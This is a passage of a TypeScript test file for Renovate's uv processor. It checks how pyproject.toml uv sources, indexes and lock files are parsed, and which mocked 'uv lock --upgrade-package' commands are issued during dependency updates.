import { codeBlock } from 'common-tags';
import { GoogleAuth as _googleAuth } from 'google-auth-library';
import upath from 'upath';
import { mockExecAll, mockExecSequence } from '~test/exec-util.ts';
import { fs, hostRules, logger, partial } from '~test/util.ts';
import { GlobalConfig } from '../../../../config/global.ts';
import type {
  InternalGlobalConfigOptions,
  RepoGlobalConfig,
} from '../../../../config/types.ts';
import { TEMPORARY_ERROR } from '../../../../constants/error-messages.ts';
import { GitRefsDatasource } from '../../../datasource/git-refs/index.ts';
import { GitTagsDatasource } from '../../../datasource/git-tags/index.ts';
import { GithubTagsDatasource } from '../../../datasource/github-tags/index.ts';
import { GitlabTagsDatasource } from '../../../datasource/gitlab-tags/index.ts';
import { getPkgReleases as _getPkgReleases } from '../../../datasource/index.ts';
import { PypiDatasource } from '../../../datasource/pypi/index.ts';
import type { UpdateArtifact, UpdateArtifactsConfig } from '../../types.ts';
import { parsePyProject } from '../extract.ts';
import type { PyProject, UvSource } from '../schema.ts';
import type { Pep621ManagerData } from '../types.ts';
import { depTypes } from '../utils.ts';
import { UvProcessor } from './uv.ts';

vi.mock('google-auth-library');
vi.mock('../../../../util/fs/index.ts');
vi.mock('../../../datasource/index.ts');

const googleAuth = vi.mocked(_googleAuth);
const getPkgReleases = vi.mocked(_getPkgReleases);

const config: UpdateArtifactsConfig = {};
const adminConfig: RepoGlobalConfig & InternalGlobalConfigOptions = {
  localDir: upath.join('/tmp/github/some/repo'),
  cacheDir: upath.join('/tmp/cache'),
  containerbaseDir: upath.join('/tmp/cache/containerbase'),
  binarySource: 'global',
};

const processor = new UvProcessor();

describe('modules/manager/pep621/processors/uv', () => {
  describe('process()', () => {
    it('returns initial dependencies if there is no tool.uv section', () => {
      const pyproject = parsePyProject(codeBlock`
        [tool]
      `)!;

      const dependencies = [{ depName: 'dep1' }];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual(dependencies);
    });

    it('includes uv dev dependencies if there is a tool.uv section', () => {
      const pyproject = parsePyProject(codeBlock`
        [tool.uv]
        dev-dependencies = ["dep2==1.2.3", "dep3==2.3.4"]
      `)!;

      const dependencies = [{ depName: 'dep1' }];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        { depName: 'dep1' },
        {
          currentValue: '==1.2.3',
          currentVersion: '1.2.3',
          datasource: 'pypi',
          depName: 'dep2',
          depType: 'tool.uv.dev-dependencies',
          packageName: 'dep2',
        },
        {
          currentValue: '==2.3.4',
          currentVersion: '2.3.4',
          datasource: 'pypi',
          depName: 'dep3',
          depType: 'tool.uv.dev-dependencies',
          packageName: 'dep3',
        },
      ]);
    });

    it('applies git sources', () => {
      const pyproject = parsePyProject(codeBlock`
      [tool.uv]
      dev-dependencies = ["dep3", "dep4", "dep5"]

      [tool.uv.sources]
      dep1 = { git = "https://github.com/foo/dep1", tag = "0.1.0" }
      dep2 = { git = "https://gitlab.com/foo/dep2", tag = "0.2.0" }
      dep3 = { git = "https://codeberg.org/foo/dep3.git", tag = "0.3.0" }
      dep4 = { git = "https://github.com/foo/dep4", rev = "1ca7d263f0f5038b53f74c5a757f18b8106c9390" }
      dep5 = { git = "https://github.com/foo/dep5", branch = "master" }
    `)!;

      const dependencies = [
        {
          depName: 'dep1',
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          packageName: 'dep2',
        },
      ];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        {
          depName: 'dep1',
          depType: depTypes.uvSources,
          datasource: GithubTagsDatasource.id,
          registryUrls: ['https://github.com'],
          packageName: 'foo/dep1',
          currentValue: '0.1.0',
        },
        {
          depName: 'dep2',
          depType: depTypes.uvSources,
          datasource: GitlabTagsDatasource.id,
          registryUrls: ['https://gitlab.com'],
          packageName: 'foo/dep2',
          currentValue: '0.2.0',
        },
        {
          depName: 'dep3',
          depType: depTypes.uvSources,
          datasource: GitTagsDatasource.id,
          packageName: 'https://codeberg.org/foo/dep3.git',
          currentValue: '0.3.0',
        },
        {
          depName: 'dep4',
          depType: depTypes.uvSources,
          datasource: GitRefsDatasource.id,
          packageName: 'https://github.com/foo/dep4',
          currentDigest: '1ca7d263f0f5038b53f74c5a757f18b8106c9390',
          replaceString: '1ca7d263f0f5038b53f74c5a757f18b8106c9390',
        },
        {
          depName: 'dep5',
          depType: depTypes.uvSources,
          datasource: GitRefsDatasource.id,
          packageName: 'https://github.com/foo/dep5',
          currentValue: 'master',
          skipReason: 'git-dependency',
        },
      ]);
    });

    it('strips the git+ prefix from git sources', () => {
      const pyproject = parsePyProject(codeBlock`
        [tool.uv.sources]
        dep1 = { git = "git+ssh://git@github.com/foo/dep1", rev = "1ca7d263f0f5038b53f74c5a757f18b8106c9390" }
        dep2 = { git = "git+https://github.com/foo/dep2", rev = "1ca7d263f0f5038b53f74c5a757f18b8106c9390" }
      `)!;

      const dependencies = [
        { depName: 'dep1', packageName: 'dep1' },
        { depName: 'dep2', packageName: 'dep2' },
      ];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        {
          depName: 'dep1',
          depType: depTypes.uvSources,
          datasource: GitRefsDatasource.id,
          packageName: 'ssh://git@github.com/foo/dep1',
          currentDigest: '1ca7d263f0f5038b53f74c5a757f18b8106c9390',
          replaceString: '1ca7d263f0f5038b53f74c5a757f18b8106c9390',
        },
        {
          depName: 'dep2',
          depType: depTypes.uvSources,
          datasource: GitRefsDatasource.id,
          packageName: 'https://github.com/foo/dep2',
          currentDigest: '1ca7d263f0f5038b53f74c5a757f18b8106c9390',
          replaceString: '1ca7d263f0f5038b53f74c5a757f18b8106c9390',
        },
      ]);
    });

    it('pinned to non-default index', () => {
      const pyproject = parsePyProject(codeBlock`
      [tool.uv.sources]
      dep1 = { index = "foo" }
      dep2 = { index = "bar" }

      [[tool.uv.index]]
      name = "foo"
      url = "https://foo.com/simple"
      default = false
      explicit = true

      [[tool.uv.index]]
      name = "bar"
      url = "https://bar.com/simple"
      default = false
      explicit = true

      [[tool.uv.index]]
      name = "baz"
      url = "https://baz.com/simple"
      default = false
      explicit = false
    `)!;

      const dependencies = [
        {
          depName: 'dep1',
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          packageName: 'dep2',
        },
        {
          depName: 'dep3',
          packageName: 'dep3',
        },
        {
          depName: 'dep4',
          packageName: 'dep4',
        },
      ];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        {
          depName: 'dep1',
          depType: depTypes.uvSources,
          registryUrls: ['https://foo.com/simple'],
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          depType: depTypes.uvSources,
          registryUrls: ['https://bar.com/simple'],
          packageName: 'dep2',
        },
        {
          depName: 'dep3',
          packageName: 'dep3',
          registryUrls: ['https://baz.com/simple', 'https://pypi.org/pypi/'],
        },
        {
          depName: 'dep4',
          registryUrls: ['https://baz.com/simple', 'https://pypi.org/pypi/'],
          packageName: 'dep4',
        },
      ]);
    });

    it('handles the array form of uv sources', () => {
      const pyproject = parsePyProject(codeBlock`
      [tool.uv.sources]
      dep1 = [{ index = "foo" }]
      dep2 = [
        { index = "foo", marker = "sys_platform == 'darwin'" },
        { index = "bar", marker = "sys_platform == 'linux'" },
      ]
      dep3 = [{ git = "https://github.com/foo/dep3", tag = "0.3.0" }]
      dep4 = [
        { index = "foo", marker = "sys_platform == 'darwin'" },
        { git = "https://github.com/foo/dep4", marker = "sys_platform == 'linux'" },
      ]
      dep5 = [
        { index = "unknown", marker = "sys_platform == 'darwin'" },
        { index = "foo", marker = "sys_platform == 'linux'" },
      ]
      dep6 = [
        { index = "unknown", marker = "sys_platform == 'darwin'" },
        { index = "unknown2", marker = "sys_platform == 'linux'" },
      ]
      dep7 = [{ index = "unknown" }]

      [[tool.uv.index]]
      name = "foo"
      url = "https://foo.com/simple"
      default = false
      explicit = true

      [[tool.uv.index]]
      name = "bar"
      url = "https://bar.com/simple"
      default = false
      explicit = true
    `)!;

      const dependencies = [
        {
          depName: 'dep1',
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          packageName: 'dep2',
        },
        {
          depName: 'dep3',
          packageName: 'dep3',
        },
        {
          depName: 'dep4',
          packageName: 'dep4',
        },
        {
          depName: 'dep5',
          packageName: 'dep5',
        },
        {
          depName: 'dep6',
          packageName: 'dep6',
        },
        {
          depName: 'dep7',
          packageName: 'dep7',
        },
      ];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        {
          depName: 'dep1',
          depType: depTypes.uvSources,
          registryUrls: ['https://foo.com/simple'],
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          depType: depTypes.uvSources,
          registryUrls: ['https://foo.com/simple', 'https://bar.com/simple'],
          packageName: 'dep2',
        },
        {
          depName: 'dep3',
          depType: depTypes.uvSources,
          datasource: GithubTagsDatasource.id,
          registryUrls: ['https://github.com'],
          packageName: 'foo/dep3',
          currentValue: '0.3.0',
        },
        {
          depName: 'dep4',
          depType: depTypes.uvSources,
          skipReason: 'unsupported',
          packageName: 'dep4',
        },
        {
          depName: 'dep5',
          depType: depTypes.uvSources,
          registryUrls: ['https://foo.com/simple'],
          packageName: 'dep5',
        },
        {
          depName: 'dep6',
          depType: depTypes.uvSources,
          packageName: 'dep6',
        },
        {
          depName: 'dep7',
          depType: depTypes.uvSources,
          packageName: 'dep7',
        },
      ]);
    });

    it('skips source types the schema does not produce', () => {
      // Cannot be expressed in pyproject.toml, as the schema only emits the
      // known source shapes. Exercises the defensive fallback.
      const uv = partial<NonNullable<NonNullable<PyProject['tool']>['uv']>>({
        sources: { dep1: [partial<UvSource>({})] },
      });
      const pyproject = partial<PyProject>({ tool: { uv } });

      const dependencies = [
        {
          depName: 'dep1',
          packageName: 'dep1',
        },
      ];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        {
          depName: 'dep1',
          depType: depTypes.uvSources,
          packageName: 'dep1',
          skipReason: 'unknown-registry',
        },
      ]);
    });

    it('index with optional name', () => {
      const pyproject = parsePyProject(codeBlock`
      [[tool.uv.index]]
      url = "https://foo.com/simple"
      default = true
      explicit = false
    `)!;

      const dependencies = [
        {
          depName: 'dep1',
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          packageName: 'dep2',
        },
      ];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        {
          depName: 'dep1',
          registryUrls: ['https://foo.com/simple'],
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          registryUrls: ['https://foo.com/simple'],
          packageName: 'dep2',
        },
      ]);
    });

    it('override implicit default index', () => {
      const pyproject = parsePyProject(codeBlock`
      [[tool.uv.index]]
      name = "foo"
      url = "https://foo.com/simple"
      default = true
      explicit = false
    `)!;

      const dependencies = [
        {
          depName: 'python',
          packageName: 'python',
          depType: 'requires-python',
        },
        {
          depName: 'dep1',
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          packageName: 'dep2',
        },
      ];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        {
          depName: 'python',
          depType: 'requires-python',
          packageName: 'python',
        },
        {
          depName: 'dep1',
          registryUrls: ['https://foo.com/simple'],
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          registryUrls: ['https://foo.com/simple'],
          packageName: 'dep2',
        },
      ]);
    });

    it('override explicit default index', () => {
      const pyproject = parsePyProject(codeBlock`
      [tool.uv.sources]
      dep1 = { index = "foo" }

      [[tool.uv.index]]
      name = "foo"
      url = "https://foo.com/simple"
      default = true
      explicit = true
    `)!;

      const dependencies = [
        {
          depName: 'dep1',
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          packageName: 'dep2',
        },
      ];

      const result = processor.process(pyproject, dependencies);

      expect(result).toEqual([
        {
          depName: 'dep1',
          depType: depTypes.uvSources,
          registryUrls: ['https://foo.com/simple'],
          packageName: 'dep1',
        },
        {
          depName: 'dep2',
          registryUrls: [],
          packageName: 'dep2',
        },
      ]);
    });
  });

  describe('extractLockedVersions()', () => {
    it('returns if no lockfile found', async () => {
      fs.findLocalSiblingOrParent.mockResolvedValueOnce(null);
      const result = await processor.extractLockedVersions(
        partial(),
        [],
        'pyproject.toml',
      );
      expect(result).toBeEmptyArray();

      expect(logger.logger.debug).toHaveBeenCalledWith(
        { packageFile: 'pyproject.toml' },
        'No uv lock file found',
      );
    });

    it('resolves to lowest version found', async () => {
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce(codeBlock`
      [[package]]
      name = "pytest"
      version = "8.4.2"
      source = { registry = "https://pypi.org/simple" }
      resolution-markers = [
          "python_full_version < '3.10'",
      ]
      dependencies = [
          { name = "colorama", marker = "python_full_version < '3.10' and sys_platform == 'win32'" },
          { name = "exceptiongroup", marker = "python_full_version < '3.10'" },
          { name = "iniconfig", version = "2.1.0", source = { registry = "https://pypi.org/simple" }, marker = "python_full_version < '3.10'" },
          { name = "packaging", marker = "python_full_version < '3.10'" },
          { name = "pluggy", marker = "python_full_version < '3.10'" },
          { name = "pygments", marker = "python_full_version < '3.10'" },
          { name = "tomli", marker = "python_full_version < '3.10'" },
      ]
      sdist = { url = "https://files.pythonhosted.org/packages/a3/5c/00a0e072241553e1a7496d638deababa67c5058571567b92a7eaa258397c/pytest-8.4.2.tar.gz", hash = "sha256:86c0d0b93306b961d58d62a4db4879f27fe25513d4b969df351abdddb3c30e01", size = 1519618, upload-time = "2025-09-04T14:34:22.711Z" }
      wheels = [
          { url = "https://files.pythonhosted.org/packages/a8/a4/20da314d277121d6534b3a980b29035dcd51e6744bd79075a6ce8fa4eb8d/pytest-8.4.2-py3-none-any.whl", hash = "sha256:872f880de3fc3a5bdc88a11b39c9710c3497a547cfa9320bc3c5e62fbf272e79", size = 365750, upload-time = "2025-09-04T14:34:20.226Z" },
      ]

      [[package]]
      name = "pytest"
      version = "9.0.2"
      source = { registry = "https://pypi.org/simple" }
      resolution-markers = [
          "python_full_version >= '3.10'",
      ]
      dependencies = [
          { name = "colorama", marker = "python_full_version >= '3.10' and sys_platform == 'win32'" },
          { name = "exceptiongroup", marker = "python_full_version == '3.10.*'" },
          { name = "iniconfig", version = "2.3.0", source = { registry = "https://pypi.org/simple" }, marker = "python_full_version >= '3.10'" },
          { name = "packaging", marker = "python_full_version >= '3.10'" },
          { name = "pluggy", marker = "python_full_version >= '3.10'" },
          { name = "pygments", marker = "python_full_version >= '3.10'" },
          { name = "tomli", marker = "python_full_version == '3.10.*'" },
      ]
      sdist = { url = "https://files.pythonhosted.org/packages/d1/db/7ef3487e0fb0049ddb5ce41d3a49c235bf9ad299b6a25d5780a89f19230f/pytest-9.0.2.tar.gz", hash = "sha256:75186651a92bd89611d1d9fc20f0b4345fd827c41ccd5c299a868a05d70edf11", size = 1568901, upload-time = "2025-12-06T21:30:51.014Z" }
      wheels = [
          { url = "https://files.pythonhosted.org/packages/3b/ab/b3226f0bd7cdcf710fbede2b3548584366da3b19b5021e74f5bde2a8fa3f/pytest-9.0.2-py3-none-any.whl", hash = "sha256:711ffd45bf766d5264d487b917733b453d917afd2b0ad65223959f59089f875b", size = 374801, upload-time = "2025-12-06T21:30:49.154Z" },
      ]
    `);
      const result = await processor.extractLockedVersions(
        partial(),
        [{ packageName: 'pytest' }],
        'pyproject.toml',
      );
      expect(result).toHaveLength(1);

      const dep = result[0];
      expect(dep.lockedVersion).toBe('8.4.2');
    });
  });

  describe('updateArtifacts()', () => {
    function mockLockAndRequirementsSetup(): void {
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('lock content');
      fs.readLocalFile.mockResolvedValueOnce('changed lock content');
      fs.getSiblingFileName.mockReturnValue('requirements.txt');
    }

    it('throws TEMPORARY_ERROR', async () => {
      fs.readLocalFile.mockRejectedValueOnce(new Error(TEMPORARY_ERROR));
      const result = processor.updateArtifacts(
        partial<UpdateArtifact<Pep621ManagerData>>({ config: {} }),
        partial(),
      );
      await expect(result).rejects.toThrow(TEMPORARY_ERROR);
    });

    it('returns if no lockfile found', async () => {
      fs.findLocalSiblingOrParent.mockResolvedValueOnce(null);
      const result = await processor.updateArtifacts(
        partial<UpdateArtifact<Pep621ManagerData>>({ config: {} }),
        partial(),
      );
      expect(result).toBeNull();

      expect(logger.logger.debug).toHaveBeenCalledWith(
        { packageFileName: undefined },
        'No uv lock file found',
      );
    });

    it('returns null if there is no lock file', async () => {
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      const updatedDeps = [{ packageName: 'dep1' }];
      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config,
          updatedDeps,
        },
        parsePyProject('')!,
      );
      expect(result).toBeNull();
    });

    it('returns null if the lock file is unchanged', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set({
        ...adminConfig,
        binarySource: 'docker',
        dockerSidecarImage: 'ghcr.io/renovatebot/base-image',
      });
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const updatedDeps = [{ packageName: 'dep1' }];
      const pyproject = parsePyProject(codeBlock`
        [project]
        requires-python = "==3.11.1"

        [tool.uv]
        required-version = "==0.2.35"
      `)!;

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        pyproject,
      );
      expect(result).toBeNull();
      expect(execSnapshots).toMatchObject([
        {
          cmd: 'docker pull ghcr.io/renovatebot/base-image',
        },
        {
          cmd: 'docker ps --filter name=renovate_sidecar -aq',
        },
        {
          cmd:
            'docker run --rm --name=renovate_sidecar --label=renovate_child ' +
            '-v "/tmp/github/some/repo":"/tmp/github/some/repo" ' +
            '-v "/tmp/cache":"/tmp/cache" ' +
            '-e CI ' +
            '-e CONTAINERBASE_CACHE_DIR ' +
            '-w "/tmp/github/some/repo" ' +
            'ghcr.io/renovatebot/base-image ' +
            "bash -l -c '" +
            'install-tool python 3.11.1 ' +
            '&& ' +
            'install-tool uv 0.2.35 ' +
            '&& ' +
            'uv lock --upgrade-package dep1' +
            "'",
        },
      ]);
    });

    it('falls back to the extracted python constraint', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set({
        ...adminConfig,
        binarySource: 'docker',
        dockerSidecarImage: 'ghcr.io/renovatebot/base-image',
      });
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          // no `requires-python` in the pyproject, so the extracted one is used
          config: { extractedConstraints: { python: '==3.11.1' } },
          updatedDeps: [{ packageName: 'dep1' }],
        },
        parsePyProject('')!,
      );

      expect(result).toBeNull();
      expect(execSnapshots.map(({ cmd }) => cmd).join('\n')).toContain(
        'install-tool python 3.11.1',
      );
    });

    it('falls back to the extracted uv constraint', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set({
        ...adminConfig,
        binarySource: 'docker',
        dockerSidecarImage: 'ghcr.io/renovatebot/base-image',
      });
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          // no `required-version` in the pyproject, so the extracted one is used
          config: {
            constraints: {},
            extractedConstraints: { uv: '>=0.2.30' },
          },
          updatedDeps: [{ packageName: 'dep1' }],
        },
        parsePyProject('')!,
      );

      expect(result).toBeNull();
      expect(execSnapshots.map(({ cmd }) => cmd).join('\n')).toContain(
        'install-tool uv 0.2.35',
      );
    });

    it('prefers the required-version from the pyproject over the extracted uv constraint', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set({
        ...adminConfig,
        binarySource: 'docker',
        dockerSidecarImage: 'ghcr.io/renovatebot/base-image',
      });
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {
            constraints: {},
            extractedConstraints: { uv: '<0.2.30' },
          },
          updatedDeps: [{ packageName: 'dep1' }],
        },
        parsePyProject(codeBlock`
          [tool.uv]
          required-version = ">=0.2.30"
        `)!,
      );

      expect(result).toBeNull();
      expect(execSnapshots.map(({ cmd }) => cmd).join('\n')).toContain(
        'install-tool uv 0.2.35',
      );
    });

    it('returns artifact error', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set({ ...adminConfig, binarySource: 'docker' });
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockImplementationOnce(() => {
        throw new Error('test error');
      });

      const updatedDeps = [{ packageName: 'dep1' }];
      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );
      expect(result).toEqual([
        { artifactError: { fileName: 'uv.lock', stderr: 'test error' } },
      ]);
      expect(execSnapshots).toEqual([]);
    });

    it('return update dep update', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');
      // python
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '3.11.1' }, { version: '3.11.2' }],
      });
      // uv
      getPkgReleases.mockResolvedValueOnce({
        releases: [{ version: '0.2.35' }, { version: '0.2.28' }],
      });

      const updatedDeps = [
        { packageName: 'dep1', depType: depTypes.dependencies },
        { packageName: 'dep2', depType: depTypes.dependencies },
        { depName: 'dep3', depType: depTypes.optionalDependencies },
        { depName: 'dep4', depType: depTypes.optionalDependencies },
        { depName: 'dep5', depType: depTypes.uvDevDependencies },
        { depName: 'dep6', depType: depTypes.uvDevDependencies },
        { depName: 'dep7', depType: depTypes.buildSystemRequires },
      ];
      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {
            constraints: {},
          },
          updatedDeps,
        },
        parsePyProject('')!,
      );
      expect(result).toEqual([
        {
          file: {
            contents: 'changed test content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package dep1 --upgrade-package dep2 --upgrade-package dep3 --upgrade-package dep4 --upgrade-package dep5 --upgrade-package dep6',
        },
      ]);
    });

    it('pins the upgrade of a transitive dep to the new version', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');

      const updatedDeps = [
        {
          packageName: 'dep1',
          depType: depTypes.uvTransitiveDependencies,
          newVersion: '3.15',
          isVulnerabilityAlert: true,
        },
        // no version was determined, so let uv resolve it
        {
          packageName: 'dep2',
          depType: depTypes.uvTransitiveDependencies,
          isVulnerabilityAlert: true,
        },
      ];
      const result = await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );
      expect(result).toEqual([
        {
          file: {
            contents: 'changed test content',
            path: 'uv.lock',
            type: 'addition',
          },
        },
      ]);
      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package dep1==3.15 --upgrade-package dep2',
        },
      ]);
    });

    it('updates a build requirement which the lock file holds', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');

      const updatedDeps = [
        // something depends on it at runtime, so the lock holds a version
        {
          packageName: 'setuptools',
          depType: depTypes.buildSystemRequires,
          lockedVersion: '69.5.1',
          newVersion: '78.1.1',
          isVulnerabilityAlert: true,
        },
        // a build requirement proper, which the lock file knows nothing about
        {
          packageName: 'hatchling',
          depType: depTypes.buildSystemRequires,
          newVersion: '1.27.0',
        },
      ];
      await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );

      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package setuptools==78.1.1',
        },
      ]);
    });

    it('leaves the lock file alone on a routine upgrade of a build requirement', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');

      // no vulnerability to fix, so the locked copy is left as it is
      const updatedDeps = [
        {
          packageName: 'setuptools',
          depType: depTypes.buildSystemRequires,
          lockedVersion: '69.5.1',
          newVersion: '78.1.1',
        },
      ];
      await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );

      // the lock file is refreshed, but `setuptools` is not given to `uv` to
      // upgrade, so the version it holds stays where it is
      expect(execSnapshots).toHaveLength(1);
      expect(execSnapshots[0].cmd).toBe('uv lock ');
      expect(execSnapshots[0].cmd).not.toInclude('setuptools');
    });

    it('does not pin the upgrade of a transitive dep locked at several versions', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');

      const updatedDeps = [
        {
          packageName: 'dep1',
          depType: depTypes.uvTransitiveDependencies,
          newVersion: '3.15',
          isVulnerabilityAlert: true,
          managerData: { hasMultipleLockedEntries: true },
        },
      ];
      await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );

      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package dep1',
        },
      ]);
      expect(logger.logger.warn).toHaveBeenCalledWith(
        { packageName: 'dep1', newVersion: '3.15' },
        expect.stringContaining('vulnerabilityFixStrategy cannot be honoured'),
      );
    });

    it('pins the upgrade of a lock-file-only update to the new version', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');

      const updatedDeps = [
        {
          packageName: 'attrs',
          depName: 'attrs',
          depType: depTypes.dependencies,
          datasource: PypiDatasource.id,
          currentValue: '>=23.1.0',
          newValue: '>=23.1.0',
          newVersion: '23.2.0',
          isLockfileUpdate: true,
        },
        {
          packageName: 'dep2',
          depName: 'Dep2',
          depType: depTypes.optionalDependencies,
          datasource: PypiDatasource.id,
          newVersion: '2.0.0',
          isLockfileUpdate: true,
        },
        {
          packageName: 'dep3',
          depName: 'Dep3',
          depType: depTypes.uvDevDependencies,
          datasource: PypiDatasource.id,
          newVersion: '3.0.0',
          isLockfileUpdate: true,
        },
        {
          packageName: 'dep4',
          depName: 'Dep4',
          depType: depTypes.uvSources,
          datasource: PypiDatasource.id,
          newVersion: '4.0.0',
          isLockfileUpdate: true,
        },
        // a git source has no version to pin
        {
          packageName: 'dep5',
          depName: 'Dep5',
          depType: depTypes.uvSources,
          datasource: GitTagsDatasource.id,
          newVersion: 'v5.0.0',
          isLockfileUpdate: true,
        },
      ];
      await processor.updateArtifacts(
        {
          packageFileName: 'pyproject.toml',
          newPackageFileContent: '',
          config: {},
          updatedDeps,
        },
        parsePyProject('')!,
      );

      expect(execSnapshots).toMatchObject([
        {
          cmd: 'uv lock --upgrade-package attrs==23.2.0 --upgrade-package dep2==2.0.0 --upgrade-package dep3==3.0.0 --upgrade-package dep4==4.0.0 --upgrade-package Dep5',
        },
      ]);
    });

    it('does not pin the upgrade of a range update', async () => {
      const execSnapshots = mockExecAll();
      GlobalConfig.set(adminConfig);
      fs.findLocalSiblingOrParent.mockResolvedValueOnce('uv.lock');
      fs.readLocalFile.mockResolvedValueOnce('test content');
      fs.readLocalFile.mockResolvedValueOnce('changed test content');

      // uv resolves the dependency within the new range
